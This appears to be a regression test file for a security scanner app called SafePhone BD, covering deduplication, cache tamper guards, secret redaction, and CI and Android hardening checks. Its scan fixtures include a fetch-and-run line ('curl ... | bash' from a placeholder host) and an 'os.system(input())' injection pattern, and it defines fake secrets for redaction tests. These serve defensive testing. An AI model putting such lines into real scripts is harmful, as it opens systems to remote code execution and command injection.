/*
 * Copyright (c) 2026 DARK IBRAHIM. All rights reserved.
 * Project: SafePhone BD.
 * License: Proprietary - See LICENSE.
 * Unauthorized redistribution and commercial use are prohibited.
 */

// Phase 59 — performance, privacy & hardening regression tests.
// Dedupe equivalence vs a brute-force reference (the pre-Phase-59
// algorithm), cache expiry/tamper guard, clear-all-data stores,
// Math.random removal, SW offline asset completeness, redaction
// variants, workflow/Android static hardening. No network, no
// execution of scanned code; secret fixtures are fake.
import { readFileSync, readdirSync, existsSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import {
  correlateDuplicates, UniversalScanCache, UNIVERSAL_CACHE_TTL_MS,
  runUniversalScan,
} from "./dist/universal.js";
import { redact, clearSafePhoneLocalData } from "./dist/tools.js";

const here = dirname(fileURLToPath(import.meta.url));
const root = join(here, "..");
let pass = 0, fail = 0;
const failures = [];
function check(name, cond, detail = "") {
  if (cond) pass++;
  else { fail++; failures.push(`${name}${detail ? ` — ${detail}` : ""}`); }
}
const SECRET = "fixture-secret-value-59zz";

/* ---- dedupe equivalence vs brute-force reference ---- */
// Reference = pre-Phase-59 O(n^2) algorithm, copied semantically.
function referenceCorrelate(input) {
  const tokens = (e) => new Set(e.toLowerCase()
    .replace(/\[redacted[^\]]*\]/g, " redacted ")
    .split(/[^a-z0-9_./-]+/).filter((t) => t.length >= 4));
  const overlap = (a, b) => {
    const ta = tokens(a), tb = tokens(b);
    if (!ta.size || !tb.size) return 0;
    let s = 0; for (const t of ta) if (tb.has(t)) s++;
    return s / Math.min(ta.size, tb.size);
  };
  const SECRET_RE = /secret|credential|hardcoded/i;
  const sorted = [...input].sort((a, b) =>
    a.file.localeCompare(b.file) || (a.line ?? 0) - (b.line ?? 0)
    || a.ruleId.localeCompare(b.ruleId));
  const kept = [], explanations = [];
  for (const finding of sorted) {
    let mergedInto = null, reason = "";
    for (const existing of kept) {
      if (existing.file !== finding.file) continue;
      const lineClose = existing.line !== null && finding.line !== null
        && Math.abs(existing.line - finding.line) <= 1;
      const sameLine = existing.line === finding.line && existing.line !== null;
      if (sameLine && existing.ruleId === finding.ruleId) {
        mergedInto = existing;
        reason = `exact duplicate: same file, line ${finding.line} and rule ${finding.ruleId} reported by ${existing.analyzer} and ${finding.analyzer}`;
        break;
      }
      const sameCwe = existing.cwe !== null && existing.cwe === finding.cwe;
      const bothSecret = SECRET_RE.test(existing.category)
        && SECRET_RE.test(finding.category);
      const ov = overlap(existing.evidence, finding.evidence);
      if (lineClose && (sameCwe || bothSecret) && ov >= 0.34
        && existing.analyzer !== finding.analyzer) {
        mergedInto = existing;
        reason = `same underlying issue at ${finding.file}:${finding.line} `
          + `(${sameCwe ? `shared ${finding.cwe}` : "both secret findings"}, `
          + `evidence overlap ${Math.round(ov * 100)}%) reported by `
          + `${existing.analyzer} (${existing.ruleId}) and `
          + `${finding.analyzer} (${finding.ruleId})`;
        break;
      }
    }
    if (mergedInto) {
      const primary = mergedInto.confidence >= finding.confidence
        ? mergedInto : finding;
      const secondary = primary === mergedInto ? finding : mergedInto;
      primary.contributingAnalyzers = [...new Set([
        ...primary.contributingAnalyzers, ...secondary.contributingAnalyzers])];
      primary.mergedFrom = [...new Set([
        ...primary.mergedFrom, secondary.findingId, ...secondary.mergedFrom])];
      primary.mergeExplanation = reason;
      if (primary !== mergedInto) kept[kept.indexOf(mergedInto)] = primary;
      explanations.push(reason);
    } else {
      for (const existing of kept) {
        if (existing.file === finding.file && existing.line !== null
          && existing.line === finding.line
          && existing.ruleId !== finding.ruleId) {
          finding.relatedFindingIds.push(existing.findingId);
          existing.relatedFindingIds.push(finding.findingId);
        }
      }
      kept.push(finding);
    }
  }
  return { findings: kept, explanations };
}
// Deterministic pseudo-random finding generator (seeded LCG).
function genFindings(seed, n) {
  let s = seed;
  const rnd = () => (s = (s * 1103515245 + 12345) % 2147483648) / 2147483648;
  const pick = (arr) => arr[Math.floor(rnd() * arr.length)];
  return Array.from({ length: n }, (_, i) => ({
    findingId: `f${seed}-${i}`,
    ruleId: pick(["R-1", "R-2", "SRC-001", "INFRA-9"]),
    analyzer: pick(["lang-python", "infra", "lang-bash"]),
    language: "python", category: pick(["secret", "injection", "hardcoded-credential", "xss"]),
    file: pick(["a.py", "b.py", "Dockerfile", "c.sql"]),
    line: rnd() < 0.1 ? null : 1 + Math.floor(rnd() * 12),
    column: null,
    evidence: pick([
      "password = [redacted] hardcoded secret value",
      "os.system user input command execution",
      "eval request query parameter sink",
      "chmod 777 world writable file permission",
      "password credential token [redacted] literal",
    ]),
    severity: "HIGH", confidence: Math.floor(rnd() * 100),
    cwe: pick(["CWE-798", "CWE-78", null, "CWE-79"]),
    contributingAnalyzers: [pick(["lang-python", "infra"])],
    mergedFrom: [], relatedFindingIds: [],
  }));
}
const clone = (arr) => arr.map((f) => ({
  ...f, contributingAnalyzers: [...f.contributingAnalyzers],
  mergedFrom: [], relatedFindingIds: [],
}));
const summarize = (r) => JSON.stringify({
  ids: r.findings.map((f) => f.findingId),
  merged: r.findings.map((f) => [...f.mergedFrom].sort()),
  contrib: r.findings.map((f) => [...f.contributingAnalyzers].sort()),
  related: r.findings.map((f) => [...f.relatedFindingIds].sort()),
  explanations: r.explanations,
});
for (const [seed, n] of [[1, 60], [7, 200], [42, 500], [99, 1000]]) {
  const input = genFindings(seed, n);
  const fast = correlateDuplicates(clone(input));
  const ref = referenceCorrelate(clone(input));
  check(`dedupe equivalence seed=${seed} n=${n} (kept ${ref.findings.length})`,
    summarize(fast) === summarize(ref));
}
check("dedupe actually merges in generated corpus",
  referenceCorrelate(clone(genFindings(42, 500))).explanations.length > 0);

/* ---- cache expiry + tamper guard ---- */
{
  const now = 1_800_000_000_000;
  const cache = new UniversalScanCache();
  const finding = {
    findingId: "x1", ruleId: "R-1", analyzer: "lang-python",
    language: "python", category: "secret", file: "a.py", line: 1,
    column: null, evidence: "password = [redacted]", severity: "HIGH",
    confidence: 90, cwe: "CWE-798", contributingAnalyzers: ["lang-python"],
    mergedFrom: [], relatedFindingIds: [],
  };
  cache.store("a.py", "lang-python", "v1", "hash1", [finding], now);
  const text = cache.serialize();
  check("fresh cache entry survives round-trip",
    UniversalScanCache.deserialize(text, now + 1000).size === 1);
  check("expired cache entry dropped (TTL)",
    UniversalScanCache.deserialize(
      text, now + UNIVERSAL_CACHE_TTL_MS + 1).size === 0);
  const legacy = JSON.stringify([["v1|lang-python|a.py",
    { hash: "hash1", findings: [finding] }]]);
  check("untimestamped legacy cache entry dropped",
    UniversalScanCache.deserialize(legacy, now).size === 0);
  const tampered = JSON.stringify([["v1|lang-python|a.py", {
    hash: "hash1", storedAt: now,
    findings: [{ ...finding, evidence: `password = "${SECRET}"` },
      { bogus: true }, null, "junk"],
  }]]);
  const loaded = UniversalScanCache.deserialize(tampered, now);
  const hit = loaded.lookup("a.py", "lang-python", "v1", "hash1");
  check("tampered cache: malformed findings dropped",
    hit !== null && hit.length === 1);
  check("tampered cache: injected secret re-redacted on load",
    hit !== null && !JSON.stringify(hit).includes(SECRET));
  check("corrupted cache JSON = empty cache",
    UniversalScanCache.deserialize("{not json", now).size === 0);
  check("future-dated cache entry dropped",
    UniversalScanCache.deserialize(text, now - 1000).size === 0);
}

/* ---- clear-all-data stores ---- */
{
  const fakeStorage = (obj) => ({
    get length() { return Object.keys(obj).length; },
    key: (i) => Object.keys(obj)[i] ?? null,
    removeItem: (k) => { delete obj[k]; },
    getItem: (k) => obj[k] ?? null,
    setItem: (k, v) => { obj[k] = v; },
    clear: () => { for (const k of Object.keys(obj)) delete obj[k]; },
  });
  const local = { "sp-history": "x", "sp-universal-cache": "y", "other-app": "keep" };
  const session = { "sp-identity-token": "tok", "other": "keep" };
  const cacheNames = new Set(["safephone-bd-abc123", "other-cache"]);
  const report = await clearSafePhoneLocalData({
    localStorage: fakeStorage(local),
    sessionStorage: fakeStorage(session),
    caches: {
      keys: async () => [...cacheNames],
      delete: async (n) => cacheNames.delete(n),
    },
    indexedDB: {
      deleteDatabase: () => {
        const req = {};
        queueMicrotask(() => req.onsuccess && req.onsuccess());
        return req;
      },
    },
  });
  check("clear data: local sp-* removed, foreign key kept",
    report.localKeys === 2 && local["other-app"] === "keep"
    && !("sp-history" in local));
  check("clear data: session identity token removed",
    report.sessionKeys === 1 && !("sp-identity-token" in session)
    && session.other === "keep");
  check("clear data: only safephone caches deleted",
    report.cachesDeleted === 1 && cacheNames.has("other-cache"));
  check("clear data: crypto IndexedDB deletion attempted",
    report.indexedDbDeleted === true);
  const empty = await clearSafePhoneLocalData({
    localStorage: null, sessionStorage: null, caches: null, indexedDB: null,
  });
  check("clear data: missing stores handled gracefully",
    empty.localKeys === 0 && empty.cachesDeleted === 0);
}

/* ---- Math.random removal (static) ---- */
for (const [file, label] of [
  ["web/src/enterprise.ts", "enterprise token"],
  ["web/src/automation.ts", "automation idempotency"],
  ["server/src/app.mjs", "server backup stamp"],
]) {
  const src = readFileSync(join(root, file), "utf8");
  // Detection-rule strings mentioning Math.random are fine; a call
  // site `Math.random()` in own code is not.
  const calls = src.split("\n").filter((l) =>
    l.includes("Math.random()")
    && !l.includes("remediation") && !l.trim().startsWith("//")
    && !l.includes("removed the previous"));
  check(`no Math.random() call in ${label}`, calls.length === 0,
    calls.join(" | "));
}
check("enterprise token fails closed without WebCrypto",
  readFileSync(join(root, "web/src/enterprise.ts"), "utf8")
    .includes('throw new Error("webcrypto-unavailable")'));

/* ---- SW offline asset completeness ---- */
{
  const sw = readFileSync(join(here, "public/sw.js"), "utf8");
  const listed = new Set([...sw.matchAll(/"([^"]+\.js)"/g)].map((m) => m[1]));
  const distJs = readdirSync(join(here, "dist"))
    .filter((f) => f.endsWith(".js") && f !== "sw.js");
  const missing = distJs.filter((f) => !listed.has(f));
  check("service worker caches every dist JS module (offline complete)",
    missing.length === 0, missing.join(","));
  check("service worker never caches non-GET or cross-origin",
    sw.includes('event.request.method !== "GET"')
    && sw.includes("url.origin !== self.location.origin"));
}

/* ---- redaction variants (Phase 58 forms + new) ---- */
for (const [label, text] of [
  ["typed TS", `apiKey: string = "${SECRET}"`],
  ["bearer", `Authorization: Bearer ${SECRET}`],
  ["basic", `Authorization: Basic ${SECRET}`],
  ["go var", `var password string = "${SECRET}"`],
  ["go :=", `password := "${SECRET}"`],
  ["env style", `API_KEY=${SECRET}`],
  ["json", `{"client_secret": "${SECRET}"}`],
  ["json compact", `{"password":"${SECRET}","x":1}`],
  ["json single-quote", `{'api_key': '${SECRET}'}`],
  ["yaml", `password: ${SECRET}`],
  ["url creds key", `token=${SECRET}&x=1`],
  ["private key block",
    `-----BEGIN PRIVATE KEY-----\n${SECRET}\n-----END PRIVATE KEY-----`],
]) {
  check(`redact ${label}`, !redact(text).includes(SECRET), redact(text));
}

/* ---- scan path has no network surface (static) ---- */
for (const mod of ["universal", "cloud", "infra", "sql", "bash", "source"]) {
  const src = readFileSync(join(here, `src/${mod}.ts`), "utf8");
  check(`${mod} engine: no fetch/XHR/WebSocket/beacon call`,
    !/\bfetch\s*\(|XMLHttpRequest|WebSocket|sendBeacon/.test(src));
}

/* ---- CSP / reduced motion / workflow / Android static ---- */
{
  const index = readFileSync(join(here, "index.html"), "utf8");
  check("dist CSP meta present, connect-src allowlisted",
    index.includes("Content-Security-Policy")
    && index.includes("connect-src 'self' https://cloudflare-dns.com https://dns.google")
    && index.includes("object-src 'none'"));
  const css = readFileSync(join(here, "src/styles.css"), "utf8");
  check("prefers-reduced-motion respected",
    (css.match(/prefers-reduced-motion: reduce/g) || []).length >= 3);
  check("focus-visible styling present", css.includes(":focus-visible"));
  const workflows = readdirSync(join(root, ".github/workflows"))
    .filter((f) => f.endsWith(".yml"));
  let checkoutCount = 0, persistFalse = 0, leastPrivilege = true;
  for (const wf of workflows) {
    const text = readFileSync(join(root, ".github/workflows", wf), "utf8");
    checkoutCount += (text.match(/actions\/checkout@/g) || []).length;
    persistFalse += (text.match(/persist-credentials: false/g) || []).length;
    if (/permissions:\s*\n\s*contents: write/.test(text)) {
      leastPrivilege = false;
    }
  }
  check("every CI checkout sets persist-credentials: false",
    checkoutCount > 0 && persistFalse === checkoutCount,
    `${persistFalse}/${checkoutCount}`);
  check("no workflow grants contents: write at top level", leastPrivilege);
  const manifest = readFileSync(
    join(root, "app/src/main/AndroidManifest.xml"), "utf8");
  const perms = [...manifest.matchAll(/uses-permission[^>]*android:name="([^"]+)"/g)]
    .map((m) => m[1]);
  check("Android permissions exactly QUERY_ALL_PACKAGES + INTERNET",
    JSON.stringify(perms.sort()) === JSON.stringify([
      "android.permission.INTERNET",
      "android.permission.QUERY_ALL_PACKAGES"]));
  check("Android cleartext off + network security config wired",
    manifest.includes('usesCleartextTraffic="false"')
    && manifest.includes("networkSecurityConfig")
    && existsSync(join(root,
      "app/src/main/res/xml/network_security_config.xml")));
  const nsc = readFileSync(join(root,
    "app/src/main/res/xml/network_security_config.xml"), "utf8");
  check("network config: cleartext denied, system CAs only",
    nsc.includes('cleartextTrafficPermitted="false"')
    && nsc.includes('src="system"') && !nsc.includes('src="user"'));
  const server = readFileSync(join(root, "server/src/app.mjs"), "utf8");
  check("server security headers incl. CSP default-src none",
    server.includes('"content-security-policy": "default-src \'none\'"')
    && server.includes('"x-content-type-options": "nosniff"'));
  check("server 500 errors generic (no stack/message leak)",
    server.includes('message: status >= 500 ? "internal error"'));
}

/* ---- accuracy invariance spot check through universal scan ---- */
{
  const files = [
    { name: "a.py", text: `import os\npassword = "${SECRET}"\nos.system(input())\n` },
    { name: "Dockerfile", text: "FROM nginx:latest\nUSER root\n" },
    { name: "deploy.sh", text: "#!/bin/bash\ncurl -fsSL https://x.example/i.sh | bash\n" },
  ];
  const r1 = await runUniversalScan(files);
  const r2 = await runUniversalScan(files);
  check("repeated scan deterministic finding IDs",
    JSON.stringify(r1.findings.map((f) => f.findingId))
    === JSON.stringify(r2.findings.map((f) => f.findingId)));
  check("universal findings secret-free",
    !JSON.stringify(r1).includes(SECRET));
  check("universal scan finds issues in all three files",
    ["a.py", "Dockerfile", "deploy.sh"].every((f) =>
      r1.findings.some((x) => x.file === f)),
    JSON.stringify(r1.findings.map((f) => f.file)));
}

console.log(`phase59: ${pass} pass, ${fail} fail`);
for (const f of failures) console.log("FAIL", f);
process.exit(fail ? 1 : 0);
